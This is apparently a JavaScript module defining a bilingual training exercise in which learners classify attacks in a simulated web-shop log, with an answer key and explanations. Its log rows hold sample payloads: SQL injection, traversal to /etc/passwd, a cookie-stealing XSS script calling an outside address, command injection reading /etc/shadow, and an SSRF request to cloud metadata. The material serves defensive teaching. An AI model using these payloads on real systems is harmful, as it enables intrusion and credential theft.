const opt = (...xs) => xs.map(([id, label]) => ({ id, label }))
const atk = { key: 'attack', label: 'Attack', options: opt(['none', 'Legitimate traffic'], ['sqli', 'SQL injection'], ['xss', 'Cross-site scripting (XSS)'], ['trav', 'Directory traversal'], ['cmd', 'Command injection'], ['ssrf', 'Server-side request forgery'], ['spray', 'Password spraying']) }
const fix = { key: 'fix', label: 'BEST mitigation', options: opt(['none', 'No action'], ['param', 'Parameterized queries'], ['encode', 'Output encoding'], ['path', 'Serve files only from an allow list'], ['shell', 'Do not pass input to a system shell'], ['egress', 'Restrict outbound requests of the server'], ['mfa', 'Require MFA']) }
const row = (key, a, f, why) => ({ key, cells: [key], answer: { attack: a, fix: f }, why })
const L = (n, t, src, req, code, note = '') => [String(n), t, src, req, code, note]
export default {
  id: 'web-attacks', title: 'Identify attacks in web logs', titlePl: 'Ataki w logach serwera WWW', day: 5, modules: [13, 11], objectives: ['2.5', '4.8', '4.1'], domain: 2, minutes: 10, difficulty: 3,
  brief: {
    en: 'Review the web application log of **shop.halden.example**.\n\n---\n\nFor each source address, select the type of activity and the BEST mitigation.\n\nUse the filter to narrow the log. Some of the activity may be legitimate.',
    pl: 'Przejrzyj log aplikacji **shop.halden.example**. Dla każdego adresu wybierz rodzaj aktywności i NAJLEPSZE zabezpieczenie.\n\nUżyj filtra, żeby zawęzić log. Część ruchu może być zwykłą aktywnością klientów.',
  },
  exam: { title: 'shop.halden.example', zones: [{ label: 'Internet', x: 2, y: 4, w: 24, h: 92 }, { label: 'Screened subnet', x: 32, y: 4, w: 66, h: 92 }], nodes: [
    { id: 'visitors', label: 'Visitors', icon: 'users', x: 13, y: 50 }, { id: 'fw', label: 'Edge firewall', icon: 'firewall', x: 42, y: 50 },
    { id: 'web', label: 'SHOP-WEB01', icon: 'server', x: 64, y: 50, tabs: [{ label: 'Application log', panel: 'log' }] }, { id: 'db', label: 'Shop database', icon: 'db', x: 88, y: 82 },
    { id: 'soc', label: 'SOC case', icon: 'checklist', x: 88, y: 18, tabs: [{ label: 'Findings', panel: 'find' }] } ],
    links: [['visitors', 'fw'], ['fw', 'web'], ['web', 'db'], ['web', 'soc']] },
  panels: [
    { id: 'log', type: 'logs', wide: true, title: { en: 'Application log', pl: 'Log aplikacji' }, columns: ['#', 'time', 'source', 'request', 'status', 'app message'], rows: [
      L(1, '10:01:12', '192.0.2.31', 'GET /search?q=student+union+select+jackets', '200', '14 results'),
      L(2, '10:01:40', '203.0.113.11', "GET /item?id=7'", '500', 'database syntax error'),
      L(3, '10:01:52', '203.0.113.11', "GET /item?id=7'+OR+'1'='1", '200', '2481 rows returned'),
      L(4, '10:02:03', '198.51.100.8', 'POST /login user=anna', '401', 'wrong password'),
      L(5, '10:02:04', '198.51.100.8', 'POST /login user=bartek', '401', 'wrong password'),
      L(6, '10:02:05', '198.51.100.8', 'POST /login user=celina', '401', 'wrong password'),
      L(7, '10:02:06', '198.51.100.8', 'POST /login user=dominik', '200', 'signed in'),
      L(8, '10:02:30', '192.0.2.31', 'GET /item?id=118', '200', ''),
      L(9, '10:03:15', '203.0.113.54', 'GET /download?file=..%2f..%2f..%2fetc%2fpasswd', '200', '1873 bytes sent'),
      L(10, '10:04:01', '198.51.100.90', 'POST /review text=<script>new Image().src="//203.0.113.99/"+document.cookie</script>', '201', 'review published'),
      L(11, '10:04:44', '203.0.113.77', 'POST /tools/ping host=127.0.0.1;cat+/etc/shadow', '200', 'output returned'),
      L(12, '10:05:20', '198.51.100.140', 'POST /import url=http://169.254.169.254/latest/meta-data/', '200', 'fetched by server'),
      L(13, '10:05:58', '192.0.2.31', 'POST /login user=ewa', '401', 'wrong password'),
      L(14, '10:06:09', '192.0.2.31', 'POST /login user=ewa', '200', 'signed in'),
    ] },
    { id: 'find', type: 'grid', wide: true, title: { en: 'Findings', pl: 'Ustalenia' }, head: [{ en: 'Source', pl: 'Źródło' }], cols: [atk, fix], rows: [
      row('192.0.2.31', 'none', 'none', { en: 'The words union and select are part of an ordinary search, and a single mistyped password is not an attack.', pl: 'Słowa union i select są częścią zwykłego wyszukiwania, a jedna pomyłka w haśle to nie atak.' }),
      row('203.0.113.11', 'sqli', 'param', { en: "The apostrophe caused a database error, and the condition OR '1'='1' returned the whole table. Parameterized queries keep data separate from SQL code.", pl: "Apostrof wywołał błąd bazy, a warunek OR '1'='1' zwrócił całą tabelę. Zapytania parametryzowane oddzielają dane od kodu SQL." }),
      row('198.51.100.8', 'spray', 'mfa', { en: 'One attempt against each account in turn is password spraying. Account lockout will not work, because no account exceeds the limit. MFA stops the sign-in even though the password is known.', pl: 'Jedna próba na każde kolejne konto to password spraying. Blokada konta nie zadziała, bo żadne nie przekracza limitu. MFA zatrzyma logowanie mimo poznanego hasła.' }),
      row('203.0.113.54', 'trav', 'path', { en: 'The sequence ..%2f is an encoded ../, which steps out of the application directory.', pl: 'Ciąg ..%2f to zakodowane ../, czyli wyjście z katalogu aplikacji.' }),
      row('198.51.100.90', 'xss', 'encode', { en: 'The script saved in the review will run for everyone who opens it and send that user\'s cookie. This is stored XSS.', pl: 'Skrypt zapisany w recenzji wykona się u każdego, kto ją otworzy, i wyśle jego cookie. To stored XSS.' }),
      row('203.0.113.77', 'cmd', 'shell', { en: 'The semicolon ends the ping command and appends a second command. The application should not pass user input to a shell.', pl: 'Średnik kończy polecenie ping i dokleja drugie. Aplikacja nie powinna przekazywać danych użytkownika do powłoki.' }),
      row('198.51.100.140', 'ssrf', 'egress', { en: 'The server itself fetched 169.254.169.254, the cloud metadata service, which can expose credentials. This is a request sent on behalf of the server.', pl: 'Serwer sam pobrał adres 169.254.169.254, czyli metadane chmury, które mogą zawierać poświadczenia. To żądanie wysłane w imieniu serwera.' }),
    ] },
  ],
  explain: { en: 'Look at three columns together: **what was sent**, **what the response code was** and **what the application replied**. A 200 code only says the server handled the request. The reply of the application shows the result (e.g. 2481 rows returned, 1873 bytes sent).\n\nTelltale signs: `\'` and `OR 1=1` mean SQL injection, `<script>` means XSS, `../` or `..%2f` means directory traversal, `;` `|` `&&` followed by a command means command injection, and an internal address in a url parameter means SSRF.', pl: 'Patrz na trzy kolumny naraz: **co wysłano**, **jaki był kod odpowiedzi** i **co odpowiedziała aplikacja**. Kod 200 mówi tylko, że serwer obsłużył żądanie. O skutku świadczy odpowiedź aplikacji (np. 2481 rows returned, 1873 bytes sent).\n\nZnaki rozpoznawcze: `\'` i `OR 1=1` to SQL injection, `<script>` to XSS, `../` lub `..%2f` to directory traversal, `;` `|` `&&` z poleceniem to command injection, wewnętrzny adres w parametrze url to SSRF.' },
}
